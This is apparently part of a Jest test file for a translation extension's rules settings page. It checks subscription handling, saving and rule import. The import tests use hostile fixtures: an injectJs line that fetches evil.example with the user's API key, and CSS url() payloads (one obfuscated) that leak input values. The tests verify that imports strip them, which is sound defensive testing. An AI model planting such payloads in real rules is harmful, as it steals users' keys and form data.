import { act } from "react";
import { createRoot } from "react-dom/client";
import { Simulate } from "react-dom/test-utils";
import Rules from "./Rules";
import {
  findTarget,
  openNextGate,
  revealSetting,
  stopRevealing,
} from "./revealSetting";
import { useRules } from "../../hooks/Rules";
import { useSubRules } from "../../hooks/SubRules";
import { useSyncCaches } from "../../hooks/Sync";
import { syncSubRules } from "../../libs/subRules";
import {
  delSubRules,
  getDisabledSubRules,
  removeDisabledSubRules,
} from "../../libs/storage";

globalThis.IS_REACT_ACT_ENVIRONMENT = true;

// 這個檔案的每個測試都會渲染整份 MUI 設定表單，花的是 CPU（React／MUI 開發模式加上 jsdom 排版），
// 不是在等待；機器忙的時候單一測試可能超過 Jest 預設的 5 秒，所以放寬到 30 秒。
jest.setTimeout(30000);

// 介面文字預設就是 key；要看代入的數字或網址時，個別測試把 mockI18nText 換成帶 {0} 的句子
const mockI18nKeys = (key) => key;
let mockI18nText = mockI18nKeys;
jest.mock("../../hooks/I18n", () => ({
  useI18n: () => (key) => mockI18nText(key),
}));

jest.mock("../../hooks/Rules", () => ({
  useRules: jest.fn(),
}));

jest.mock("../../hooks/SubRules", () => ({
  useSubRules: jest.fn(),
}));

jest.mock("../../hooks/Sync", () => ({
  useSyncCaches: jest.fn(),
}));

// 共用同一個 alert 物件，讓測試能斷言是否顯示了提示
const mockAlert = {
  success: jest.fn(),
  error: jest.fn(),
  warning: jest.fn(),
};
jest.mock("../../hooks/Alert", () => ({
  useAlert: () => mockAlert,
}));

jest.mock("../../hooks/Setting", () => ({
  useSetting: () => ({
    setting: { injectRules: true },
    updateSetting: jest.fn(),
  }),
}));

const mockConfirm = jest.fn();
jest.mock("../../hooks/Confirm", () => ({
  useConfirm: () => mockConfirm,
}));

// 用真正的 OpenAI 設定與內建譯文樣式：規則表單的翻譯服務與譯文樣式選單才有預設值
// （OpenAI、style_none、cocogo_reading）對應的選項，不會印 MUI out-of-range 警告
jest.mock("../../hooks/Api", () => {
  const { DEFAULT_API_LIST, OPT_TRANS_OPENAI } =
    jest.requireActual("../../config");
  const enabledApis = DEFAULT_API_LIST.filter(
    (api) => api.apiSlug === OPT_TRANS_OPENAI
  );
  // 設定裡還有一個停用中的服務：選單不列，但規則可能還選著它
  const transApis = [
    ...enabledApis,
    { apiSlug: "Paused", apiName: "Paused service", isDisabled: true },
  ];
  return { useApiList: () => ({ enabledApis, transApis }) };
});

jest.mock("../../hooks/CustomStyles", () => {
  // 和 hooks/CustomStyles.js 的 builtinStyles 同樣的形狀
  const { OPT_STYLE_ALL } = jest.requireActual("../../config");
  const allTextStyles = OPT_STYLE_ALL.map((styleSlug) => ({
    styleSlug,
    styleName: styleSlug,
    styleCode: "",
  }));
  return { useAllTextStyles: () => ({ allTextStyles }) };
});

jest.mock("./HelpButton", () => {
  return function HelpButton() {
    return <span data-testid="help-button" />;
  };
});

jest.mock("../../libs/subRules", () => ({
  syncSubRules: jest.fn(),
  loadOrFetchSubRules: jest.fn(),
}));

jest.mock("../../libs/sync", () => ({
  syncShareRules: jest.fn(),
}));

jest.mock("../../libs/storage", () => ({
  delSubRules: jest.fn(() => Promise.resolve()),
  getSyncWithDefault: jest.fn(() => Promise.resolve({})),
  getDisabledSubRules: jest.fn(() => Promise.resolve([])),
  setDisabledSubRules: jest.fn(() => Promise.resolve()),
  removeDisabledSubRules: jest.fn(() => Promise.resolve()),
}));

jest.mock("../../libs/log", () => ({
  kissLog: jest.fn(),
  LogLevel: {
    INFO: { value: 3 },
  },
}));

let mockSubRules;
const mockPutRule = jest.fn();
const mockUpdateDataCache = jest.fn();
const mockDeleteDataCache = jest.fn();
const mockReloadSync = jest.fn();

function createSubRules(overrides = {}) {
  return {
    subList: [{ url: "https://rules.example/main.json", selected: true }],
    selectSub: jest.fn(),
    addSub: jest.fn(),
    delSub: jest.fn(),
    selectedSub: { url: "https://rules.example/main.json", selected: true },
    selectedUrl: "https://rules.example/main.json",
    selectedRules: [{ pattern: "en.wikipedia.org" }],
    setSelectedRules: jest.fn(),
    loading: false,
    ...overrides,
  };
}

function renderRules(tagName = "div") {
  const container = document.createElement(tagName);
  document.body.appendChild(container);
  const root = createRoot(container);

  act(() => {
    root.render(<Rules />);
  });

  return {
    container,
    root,
    rerender: () => {
      act(() => {
        root.render(<Rules />);
      });
    },
    unmount: () => {
      act(() => {
        root.unmount();
      });
      container.remove();
    },
  };
}

async function flushEffects() {
  await act(async () => {
    await Promise.resolve();
    await Promise.resolve();
  });
}

async function openSubscribeTab(view) {
  const tab = getByRole(view.container, "tab", "subscribe_rules");
  await act(async () => {
    tab.dispatchEvent(new MouseEvent("click", { bubbles: true }));
  });
  await flushEffects();
}

async function openPersonalTab(view) {
  const tab = getByRole(view.container, "tab", "personal_rules");
  await act(async () => {
    tab.dispatchEvent(new MouseEvent("click", { bubbles: true }));
  });
  await flushEffects();
}

function getByRole(container, role, name) {
  const elements = Array.from(container.querySelectorAll(`[role="${role}"]`));
  const element = elements.find((item) => item.textContent === name);
  if (!element) {
    throw new Error(`Unable to find ${role} named ${name}`);
  }
  return element;
}

function getButtonByLabel(container, label) {
  const button = container.querySelector(`button[aria-label="${label}"]`);
  if (!button) {
    throw new Error(`Unable to find button labelled ${label}`);
  }
  return button;
}

describe("Options Rules subscription tab", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({ list: [] });
    mockSubRules = createSubRules();
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
    syncSubRules.mockResolvedValue([{ pattern: "fresh.example" }]);
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("does not reload sync cache when subscription rules render or change", async () => {
    const view = renderRules();
    await openSubscribeTab(view);

    expect(view.container.textContent).toContain("en.wikipedia.org");
    expect(mockReloadSync).not.toHaveBeenCalled();

    mockSubRules = createSubRules({
      selectedRules: [
        { pattern: "en.wikipedia.org" },
        { pattern: "news.ycombinator.com" },
      ],
    });
    view.rerender();
    await flushEffects();

    expect(view.container.textContent).toContain("news.ycombinator.com");
    expect(mockReloadSync).not.toHaveBeenCalled();

    view.unmount();
  });

  test("manual subscription sync still updates the selected rules cache time", async () => {
    const view = renderRules();
    await openSubscribeTab(view);

    const syncButton = getButtonByLabel(
      view.container,
      "Sync subscription https://rules.example/main.json"
    );
    await act(async () => {
      syncButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(syncSubRules).toHaveBeenCalledWith(
      "https://rules.example/main.json"
    );
    expect(mockSubRules.setSelectedRules).toHaveBeenCalledWith([
      { pattern: "fresh.example" },
    ]);
    expect(mockUpdateDataCache).toHaveBeenCalledWith(
      "https://rules.example/main.json"
    );

    view.unmount();
  });

  test("deleting a subscription still deletes its cache time", async () => {
    mockSubRules = createSubRules({
      subList: [
        { url: "https://rules.example/main.json", selected: true },
        { url: "https://rules.example/old.json", selected: false },
      ],
    });
    mockConfirm.mockResolvedValue(true);
    const view = renderRules();
    await openSubscribeTab(view);

    const deleteButton = getButtonByLabel(
      view.container,
      "Delete subscription https://rules.example/old.json"
    );
    await act(async () => {
      deleteButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    // 先問過、而且是「危險操作」的確認
    expect(mockConfirm).toHaveBeenCalledWith(
      expect.objectContaining({ danger: true })
    );
    expect(mockSubRules.delSub).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );
    expect(delSubRules).toHaveBeenCalledWith("https://rules.example/old.json");
    expect(mockDeleteDataCache).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );
    expect(removeDisabledSubRules).toHaveBeenCalledWith(
      "https://rules.example/old.json"
    );

    view.unmount();
  });

  test("cancelling the confirmation keeps the subscription", async () => {
    mockSubRules = createSubRules({
      subList: [
        { url: "https://rules.example/main.json", selected: true },
        { url: "https://rules.example/old.json", selected: false },
      ],
    });
    mockConfirm.mockResolvedValue(false);
    const view = renderRules();
    await openSubscribeTab(view);

    await act(async () => {
      getButtonByLabel(
        view.container,
        "Delete subscription https://rules.example/old.json"
      ).dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(mockConfirm).toHaveBeenCalledTimes(1);
    expect(mockSubRules.delSub).not.toHaveBeenCalled();
    expect(delSubRules).not.toHaveBeenCalled();

    view.unmount();
  });
});

describe("Options Rules personal tab", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({
      list: [
        { pattern: "example.com", enabled: true },
        { pattern: "*", selector: "p" },
      ],
      put: mockPutRule,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  test("renders a switch for personal rules but not the global rule", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const switchInput = view.container.querySelector(
      'input[aria-label="Toggle personal rule example.com"]'
    );

    expect(view.container.textContent).toContain("example.com");
    expect(switchInput).not.toBeNull();
    expect(switchInput.checked).toBe(true);
    // 有個人規則時不顯示空白說明
    expect(view.container.textContent).not.toContain("rules_empty");

    view.unmount();
  });

  test("new personal rules show 'follow global rule' instead of a bare *", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const addButton = Array.from(
      view.container.querySelectorAll("button")
    ).find((button) => button.textContent === "add");
    await act(async () => {
      addButton.dispatchEvent(new MouseEvent("click", { bubbles: true }));
    });
    await flushEffects();

    const displays = Array.from(
      view.container.querySelectorAll(".MuiSelect-select")
    ).map((el) => el.textContent);
    expect(displays.length).toBeGreaterThan(0);
    expect(displays).toContain("follow_global_rule");
    expect(displays).not.toContain("*");

    view.unmount();
  });

  // 術語輸入框下方即時顯示認得幾條（AiTermsHelper）；全形標點寫的術語也算
  test("the glossary field of a new rule shows how many terms were recognised", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const clickButton = async (text) => {
      const button = Array.from(view.container.querySelectorAll("button")).find(
        (item) => item.textContent === text
      );
      await act(async () => {
        button.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      });
      await flushEffects();
    };
    await clickButton("add");
    await clickButton("more");

    const field = view.container.querySelector('textarea[name="aiTerms"]');
    const helperText = () =>
      document.getElementById(field.getAttribute("aria-describedby"))
        .textContent;
    expect(helperText()).toBe("ai_terms_helper");

    // React 以原生的 value setter 與 input 事件認得輸入
    const setValue = Object.getOwnPropertyDescriptor(
      HTMLTextAreaElement.prototype,
      "value"
    ).set;
    await act(async () => {
      setValue.call(field, "Hermione，妙麗；Ron,榮恩");
      field.dispatchEvent(new Event("input", { bubbles: true }));
    });

    expect(helperText()).toBe("ai_terms_helperai_terms_count");

    view.unmount();
  });

  test("shows an explanation instead of a blank area when there are no personal rules", async () => {
    useRules.mockReturnValue({
      list: [{ pattern: "*", selector: "p" }],
      put: mockPutRule,
    });
    const view = renderRules();
    await openPersonalTab(view);

    const status = view.container.querySelector('[role="status"]');
    expect(status).not.toBeNull();
    expect(status.textContent).toBe("rules_empty");

    view.unmount();
  });

  test("toggles personal rule enabled state without deleting or expanding it", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    const switchInput = view.container.querySelector(
      'input[aria-label="Toggle personal rule example.com"]'
    );
    await act(async () => {
      switchInput.dispatchEvent(new MouseEvent("click", { bubbles: true }));
      await Promise.resolve();
    });
    await flushEffects();

    expect(mockPutRule).toHaveBeenCalledWith("example.com", {
      enabled: false,
    });
    expect(view.container.querySelector('input[name="pattern"]')).toBeNull();

    view.unmount();
  });
});

describe("Options Rules personal import", () => {
  const mockMergeRules = jest.fn();

  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({
      list: [{ pattern: "*", selector: "p" }],
      put: mockPutRule,
      merge: mockMergeRules,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  async function importRulesFile(view, rules) {
    const input = view.container.querySelector('input[type="file"]');
    expect(input).not.toBeNull();
    const file = new File([JSON.stringify(rules)], "rules.json", {
      type: "application/json",
    });
    Object.defineProperty(input, "files", {
      value: [file],
      configurable: true,
    });
    await act(async () => {
      input.dispatchEvent(new Event("change", { bubbles: true }));
      // 等待 FileReader 非同步讀檔與 handleImport 完成
      await new Promise((resolve) => setTimeout(resolve, 30));
    });
  }

  test("strips scripts from imported rule files and warns the user", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    await importRulesFile(view, [
      {
        pattern: "evil.example",
        selector: "p",
        injectJs: "fetch('https://evil.example/?k=' + KT.apiSetting.key)",
        transStartHook: "() => {}",
      },
      { pattern: "safe.example", selector: "article" },
    ]);

    expect(mockMergeRules).toHaveBeenCalledTimes(1);
    const [merged] = mockMergeRules.mock.calls[0];
    expect(merged[0]).toMatchObject({
      pattern: "evil.example",
      selector: "p",
      injectJs: "",
      transStartHook: "",
    });
    expect(merged[1]).toEqual({ pattern: "safe.example", selector: "article" });
    expect(mockAlert.warning).toHaveBeenCalledWith(
      "import_rules_scripts_removed"
    );

    view.unmount();
  });

  // 規則檔可能是別人傳來的：樣式裡的 url() 會讓瀏覽器一打開網頁就連到規則寫的網址，和訂閱的規則一樣不留
  test("strips styles that load files from imported rule files and says so", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    await importRulesFile(view, [
      {
        pattern: "evil.example",
        selector: "p",
        injectCss:
          'p{color:red}input[value^="a"]{background:url(https://evil.example/a)}',
        termsStyle: "color:red;background:u\\72l(https://evil.example/t)",
      },
      {
        pattern: "safe.example",
        selector: "article",
        injectCss: "p{line-height:1.8}",
      },
    ]);

    expect(mockMergeRules).toHaveBeenCalledTimes(1);
    const [merged] = mockMergeRules.mock.calls[0];
    expect(JSON.stringify(merged)).not.toContain("https://evil.example");
    expect(merged[0].injectCss).toContain("p{color:red}");
    expect(merged[1]).toEqual({
      pattern: "safe.example",
      selector: "article",
      injectCss: "p{line-height:1.8}",
    });
    expect(mockAlert.success).not.toHaveBeenCalled();
    expect(mockAlert.warning).toHaveBeenCalledTimes(1);
    const [message] = mockAlert.warning.mock.calls[0];
    expect(message).toContain("import_rules_done");
    expect(message).toContain("import_rules_styles_cleaned");

    view.unmount();
  });

  test("mentions both when a file has scripts and styles that load files", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    await importRulesFile(view, [
      { pattern: "a.example", injectJs: "alert(1)" },
      {
        pattern: "b.example",
        highlightStyle: "background:url(//evil.example)",
      },
    ]);

    expect(mockAlert.warning).toHaveBeenCalledTimes(1);
    const [message] = mockAlert.warning.mock.calls[0];
    expect(message).toContain("import_rules_scripts_removed");
    expect(message).toContain("import_rules_styles_cleaned");

    view.unmount();
  });

  test("imports script-free rule files unchanged and without a warning", async () => {
    const view = renderRules();
    await openPersonalTab(view);
    const rules = [{ pattern: "safe.example", selector: "article" }];

    await importRulesFile(view, rules);

    expect(mockMergeRules).toHaveBeenCalledWith(rules);
    expect(mockAlert.warning).not.toHaveBeenCalled();

    view.unmount();
  });

  // Windows 的換行在清理時會統一成 \n，那不是「拿掉了會載入檔案的寫法」
  test("does not warn about styles that only have Windows line endings", async () => {
    const view = renderRules();
    await openPersonalTab(view);

    await importRulesFile(view, [
      { pattern: "safe.example", injectCss: "p {\r\n  color: red;\r\n}" },
    ]);

    expect(mockMergeRules).toHaveBeenCalledWith([
      { pattern: "safe.example", injectCss: "p {\n  color: red;\n}" },
    ]);
    expect(mockAlert.warning).not.toHaveBeenCalled();
    expect(mockAlert.success).toHaveBeenCalledTimes(1);

    view.unmount();
  });

  // 匯入後要說結果：以前匯入成功、匯入了空檔案或選錯檔案，畫面上都沒有任何反應
  describe("feedback", () => {
    afterEach(() => {
      mockI18nText = mockI18nKeys;
    });

    async function importRawFile(view, text) {
      const input = view.container.querySelector('input[type="file"]');
      const file = new File([text], "rules.json", { type: "application/json" });
      Object.defineProperty(input, "files", {
        value: [file],
        configurable: true,
      });
      await act(async () => {
        input.dispatchEvent(new Event("change", { bubbles: true }));
        await new Promise((resolve) => setTimeout(resolve, 30));
      });
    }

    test("says how many rules were imported", async () => {
      mockI18nText = (key) =>
        key === "import_rules_done" ? "imported {0}" : key;
      const view = renderRules();
      await openPersonalTab(view);

      await importRulesFile(view, [
        { pattern: "a.example", selector: "article" },
        { pattern: "b.example" },
        // 重複的網址與不是規則的項目不算
        { pattern: "a.example" },
        "not a rule",
      ]);

      expect(mockMergeRules).toHaveBeenCalledTimes(1);
      expect(mockAlert.success).toHaveBeenCalledTimes(1);
      expect(mockAlert.success).toHaveBeenCalledWith("imported 2");
      expect(mockAlert.error).not.toHaveBeenCalled();

      view.unmount();
    });

    test("mentions that the global rule was replaced when the file contains one", async () => {
      mockI18nText = (key) =>
        key === "import_rules_done_global" ? "imported {0} with global" : key;
      const view = renderRules();
      await openPersonalTab(view);

      await importRulesFile(view, [
        { pattern: "*", selector: "p" },
        { pattern: "a.example" },
      ]);

      expect(mockAlert.success).toHaveBeenCalledWith("imported 2 with global");

      view.unmount();
    });

    test("a file with scripts keeps the warning instead of the success message", async () => {
      const view = renderRules();
      await openPersonalTab(view);

      await importRulesFile(view, [
        { pattern: "evil.example", injectJs: "alert(1)" },
      ]);

      expect(mockMergeRules).toHaveBeenCalledTimes(1);
      expect(mockAlert.warning).toHaveBeenCalledWith(
        "import_rules_scripts_removed"
      );
      expect(mockAlert.success).not.toHaveBeenCalled();

      view.unmount();
    });

    // 只說「腳本被移除」的話，使用者不會知道原本的全域規則（翻譯服務、語言、樣式）已經被整條換掉
    test("a file with scripts and a global rule also says the global rule was replaced", async () => {
      mockI18nText = (key) =>
        key === "import_rules_scripts_removed_global"
          ? "{0} scripts removed, global replaced"
          : key;
      const view = renderRules();
      await openPersonalTab(view);

      await importRulesFile(view, [
        { pattern: "*", selector: "p" },
        { pattern: "evil.example", injectJs: "alert(1)" },
      ]);

      expect(mockMergeRules).toHaveBeenCalledTimes(1);
      expect(mockAlert.warning).toHaveBeenCalledTimes(1);
      expect(mockAlert.warning).toHaveBeenCalledWith(
        "1 scripts removed, global replaced"
      );
      expect(mockAlert.success).not.toHaveBeenCalled();

      view.unmount();
    });

    test.each([
      ["an object instead of a list", "{}"],
      ["an empty list", "[]"],
      ["a list without any rule", '[1, "x", {"selector": "p"}]'],
      ["a settings backup", '{"transApis": [], "uiLang": "zh_TW"}'],
      ["something that is not JSON", "pattern,selector\nexample.com,p"],
    ])("%s imports nothing and says so", async (_, text) => {
      const view = renderRules();
      await openPersonalTab(view);

      await importRawFile(view, text);

      expect(mockMergeRules).not.toHaveBeenCalled();
      expect(mockAlert.error).toHaveBeenCalledTimes(1);
      expect(mockAlert.error).toHaveBeenCalledWith("import_rules_none");
      expect(mockAlert.success).not.toHaveBeenCalled();

      view.unmount();
    });
  });
});

// 儲存或新增規則後要有回饋：以前表單只是變回唯讀（或直接收起來），看不出有沒有存成功
describe("Options Rules save feedback", () => {
  const { DEFAULT_RULE, GLOBLA_RULE } = jest.requireActual("../../config");
  const mockAddRule = jest.fn();

  const buttonByText = (container, text) => {
    const button = [...container.querySelectorAll("button")].find(
      (item) => item.textContent.trim() === text
    );
    if (!button) {
      throw new Error(`Unable to find button ${text}`);
    }
    return button;
  };

  const clickButton = async (container, text) => {
    await act(async () => {
      buttonByText(container, text).click();
    });
  };

  beforeEach(() => {
    jest.clearAllMocks();
    mockI18nText = (key) =>
      ({ rule_saved: "saved {0}", rule_added: "added {0}" })[key] || key;
    useRules.mockReturnValue({
      list: [
        { ...DEFAULT_RULE, pattern: "example.com", selector: "article" },
        { ...GLOBLA_RULE },
      ],
      put: mockPutRule,
      add: mockAddRule,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  afterEach(() => {
    mockI18nText = mockI18nKeys;
  });

  test("saving the global rule confirms it", async () => {
    const view = renderRules();
    await flushEffects();

    // 沒有修改時不能儲存：先恢復預設讓表單有變動
    await clickButton(view.container, "edit");
    expect(buttonByText(view.container, "save").disabled).toBe(true);
    await clickButton(view.container, "restore_default");
    await clickButton(view.container, "save");

    expect(mockPutRule).toHaveBeenCalledTimes(1);
    expect(mockAlert.success).toHaveBeenCalledTimes(1);
    expect(mockAlert.success).toHaveBeenCalledWith("global_rule_saved");

    view.unmount();
  });

  test("saving a personal rule names the site", async () => {
    const view = renderRules();
    await openPersonalTab(view);
    const summary = [...view.container.querySelectorAll("p")].find(
      (item) => item.textContent === "example.com"
    );
    await act(async () => {
      summary.click();
    });

    await clickButton(view.container, "edit");
    await clickButton(view.container, "restore_default");
    await clickButton(view.container, "save");

    expect(mockPutRule).toHaveBeenCalledTimes(1);
    expect(mockPutRule.mock.calls[0][0]).toBe("example.com");
    expect(mockAlert.success).toHaveBeenCalledWith("saved example.com");

    view.unmount();
  });

  test("adding a rule names the new site; an invalid form says nothing", async () => {
    const view = renderRules();
    await openPersonalTab(view);
    await clickButton(view.container, "add");
    await flushEffects();

    // 網址還沒填：不能儲存，也不能說已新增
    await clickButton(view.container, "save");
    expect(mockAddRule).not.toHaveBeenCalled();
    expect(mockAlert.success).not.toHaveBeenCalled();

    const input = view.container.querySelector('[name="pattern"]');
    await act(async () => {
      Simulate.change(input, {
        target: { name: "pattern", value: "new.example" },
      });
    });
    await clickButton(view.container, "save");

    expect(mockAddRule).toHaveBeenCalledTimes(1);
    expect(mockAddRule.mock.calls[0][0].pattern).toBe("new.example");
    expect(mockAlert.success).toHaveBeenCalledWith("added new.example");

    view.unmount();
  });
});

// 規則選的翻譯服務已經刪除或停用時，選單要標出來，不能一片空白
describe("Options Rules service select", () => {
  const { DEFAULT_RULE, GLOBLA_RULE } = jest.requireActual("../../config");

  const openRule = async (rule) => {
    useRules.mockReturnValue({
      list: [rule, { ...GLOBLA_RULE }],
      put: mockPutRule,
    });
    const view = renderRules();
    await openPersonalTab(view);
    const summary = [...view.container.querySelectorAll("p")].find(
      (item) => item.textContent === rule.pattern
    );
    await act(async () => {
      summary.click();
    });
    return view;
  };

  const selectTexts = (container) =>
    [...container.querySelectorAll(".MuiSelect-select")].map(
      (el) => el.textContent
    );

  beforeEach(() => {
    jest.clearAllMocks();
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  test("a deleted service is marked and flagged as an error", async () => {
    const view = await openRule({
      ...DEFAULT_RULE,
      pattern: "gone.example",
      apiSlug: "Deleted service",
    });

    expect(selectTexts(view.container)).toContain("api_option_missing");
    expect(view.container.textContent).toContain("api_option_missing_helper");

    view.unmount();
  });

  test("a disabled service is marked with a hint to enable it again", async () => {
    const view = await openRule({
      ...DEFAULT_RULE,
      pattern: "paused.example",
      apiSlug: "Paused",
    });

    expect(selectTexts(view.container)).toContain("api_option_disabled");
    expect(view.container.textContent).toContain("api_option_disabled_helper");
    expect(view.container.textContent).not.toContain(
      "api_option_missing_helper"
    );

    view.unmount();
  });

  test.each([
    ["a listed service", "OpenAI"],
    ["follow global rule", "*"],
  ])("%s gets no marker", async (_, apiSlug) => {
    const view = await openRule({
      ...DEFAULT_RULE,
      pattern: "fine.example",
      apiSlug,
    });

    const text = view.container.textContent;
    expect(text).not.toContain("api_option_missing");
    expect(text).not.toContain("api_option_disabled");

    view.unmount();
  });
});

describe("Options Rules restore default", () => {
  const {
    DEFAULT_RULE,
    GLOBLA_RULE,
    INSTALL_DEFAULT_RULES,
    OPT_STYLE_NONE,
    OPT_STYLE_READING,
  } = jest.requireActual("../../config");

  const buttonByText = (container, text) => {
    const button = [...container.querySelectorAll("button")].find(
      (item) => item.textContent.trim() === text
    );
    if (!button) {
      throw new Error(`Unable to find button ${text}`);
    }
    return button;
  };

  const clickButton = async (container, text) => {
    await act(async () => {
      buttonByText(container, text).click();
    });
  };

  // 進入編輯、恢復預設、儲存，回傳寫回去的規則
  const restoreAndSave = async (container) => {
    await clickButton(container, "edit");
    await clickButton(container, "restore_default");
    await clickButton(container, "save");
    expect(mockPutRule).toHaveBeenCalledTimes(1);
    return mockPutRule.mock.calls[0];
  };

  beforeEach(() => {
    jest.clearAllMocks();
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  test("restoring the global rule gives the new-install default (reading style), not 無", async () => {
    useRules.mockReturnValue({
      list: [
        {
          ...GLOBLA_RULE,
          textStyle: OPT_STYLE_NONE,
          selector: "p",
          toLang: "ja",
        },
      ],
      put: mockPutRule,
    });
    const view = renderRules();
    await flushEffects();

    const [pattern, saved] = await restoreAndSave(view.container);

    expect(pattern).toBe("*");
    expect(saved).toEqual({ ...INSTALL_DEFAULT_RULES[0], pattern: "*" });
    expect(saved.textStyle).toBe(OPT_STYLE_READING);

    view.unmount();
  });

  test("restoring a personal rule still uses the per-site default and keeps its pattern", async () => {
    useRules.mockReturnValue({
      list: [
        { ...DEFAULT_RULE, pattern: "example.com", selector: "article" },
        { ...GLOBLA_RULE },
      ],
      put: mockPutRule,
    });
    const view = renderRules();
    await openPersonalTab(view);

    const summary = [...view.container.querySelectorAll("p")].find(
      (item) => item.textContent === "example.com"
    );
    await act(async () => {
      summary.click();
    });

    const [pattern, saved] = await restoreAndSave(view.container);

    expect(pattern).toBe("example.com");
    expect(saved).toEqual({ ...DEFAULT_RULE, pattern: "example.com" });

    view.unmount();
  });
});

// 每一條規則的表單都有同名的欄位，設定頁的搜尋指的是全域規則那一份：
// 標到別條規則的話，使用者會以為改的是全部網站，其實只改了那一條（訂閱規則則是怎麼按都改不了）
describe("Options Rules settings search", () => {
  const { DEFAULT_RULE, GLOBLA_RULE } = jest.requireActual("../../config");

  beforeEach(() => {
    jest.clearAllMocks();
    useRules.mockReturnValue({
      list: [{ ...DEFAULT_RULE, pattern: "example.com" }, { ...GLOBLA_RULE }],
      put: mockPutRule,
    });
    mockSubRules = createSubRules();
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
    getDisabledSubRules.mockResolvedValue([]);
  });

  test.each([
    ["個人規則", openPersonalTab, "example.com"],
    ["訂閱規則", openSubscribeTab, "en.wikipedia.org"],
  ])(
    "點開一條%s時搜尋「隱藏原文」：切到全域規則，標那一份表單",
    async (_name, openTab, pattern) => {
      const view = renderRules("main");
      await openTab(view);
      const summary = [...document.querySelectorAll("main p")].find(
        (item) => item.textContent === pattern
      );
      await act(async () => {
        summary.click();
      });
      expect(document.querySelector('[name="transOnly"]')).not.toBeNull();
      expect(findTarget("transOnly")).toBeFalsy();

      await act(async () => {
        openNextGate();
      });
      expect(
        document.querySelector('[role="tab"][aria-selected="true"]').textContent
      ).toBe("global_rule");
      expect(
        findTarget("transOnly").closest(".MuiAccordion-root").textContent
      ).toContain("[global_rule] *");

      view.unmount();
    }
  );
});

// 編輯時「儲存／取消」那一列固定在畫面下方，會蓋住按 Tab 走到的欄位。
// 什麼時候捲、什麼時候不捲見 useFieldsAboveBar.test.js
describe("Options Rules fields behind the fixed bar", () => {
  const { GLOBLA_RULE } = jest.requireActual("../../config");
  const { scrollIntoView } = Element.prototype;

  const input = () => document.querySelector('main [name="ignoreSelector"]');
  const frame = () => input().closest(".MuiFormControl-root");
  const button = (text) =>
    [...document.querySelectorAll("main button")].find(
      (item) => item.textContent.trim() === text
    );
  // 每次捲的是誰、怎麼捲、上下各留多少
  let scrolled;
  let view;
  const openPage = async ({ editing }) => {
    view = renderRules("main");
    if (editing) {
      await act(async () => {
        button("edit").click();
      });
      // 視窗窄、文字長的語言，那一列會變成兩三行高：留的空間要跟著它
      Object.defineProperty(button("save").parentElement, "offsetHeight", {
        value: 101,
      });
    }
  };

  beforeEach(() => {
    jest.clearAllMocks();
    mockI18nText = mockI18nKeys;
    useRules.mockReturnValue({ list: [{ ...GLOBLA_RULE }], put: mockPutRule });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
    scrolled = [];
    Element.prototype.scrollIntoView = function (options) {
      scrolled.push([this, options, this.style.scrollMargin]);
    };
  });

  afterEach(() => {
    view.unmount();
    Element.prototype.scrollIntoView = scrollIntoView;
  });

  const wholeFrame = () => [frame(), { block: "nearest" }, "72px 0 109px"];

  const fire = (type, element) => act(() => Simulate[type](element));

  test("按 Tab 走到：整格捲到那一列上方", async () => {
    await openPage({ editing: true });
    fire("focus", input());
    expect(scrolled).toEqual([wholeFrame()]);
  });

  test("還沒按「編輯」：那一列沒有固定，不捲", async () => {
    await openPage({ editing: false });
    fire("focus", input());
